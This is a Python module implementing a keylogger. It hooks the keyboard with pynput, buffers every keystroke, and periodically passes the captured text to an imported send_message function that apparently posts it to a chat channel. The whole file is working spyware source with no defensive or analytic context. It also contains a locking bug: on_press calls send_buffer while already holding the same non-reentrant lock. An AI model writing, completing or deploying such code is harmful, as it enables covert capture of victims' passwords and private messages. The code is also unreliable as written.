import threading
import time
from pynput import keyboard
from transmitter import send_message
from config import KEYLOG_INTERVAL, MAX_KEYLOG_BUFFER

class KeyLogger:
    def __init__(self):
        self.buffer = ""
        self.lock = threading.Lock()
        self.running = True

    def on_press(self, key):
        try:
            k = str(key.char)
        except AttributeError:
            if key == keyboard.Key.space:
                k = " "
            elif key == keyboard.Key.enter:
                k = "\n"
            else:
                k = f" [{str(key)}] "
        
        with self.lock:
            self.buffer += k
            if len(self.buffer) >= MAX_KEYLOG_BUFFER:
                self.send_buffer()

    def send_buffer(self):
        with self.lock:
            if self.buffer:
                send_message(f"**[Keyboard Log]**\n```{self.buffer}```")
                self.buffer = ""

    def timer_loop(self):
        while self.running:
            time.sleep(KEYLOG_INTERVAL)
            self.send_buffer()

    def start(self):
        # Start the timer loop in a separate thread
        thread = threading.Thread(target=self.timer_loop, daemon=True)
        thread.start()

        # Start the keyboard listener
        with keyboard.Listener(on_press=self.on_press) as listener:
            listener.join()

    def stop(self):
        self.running = False
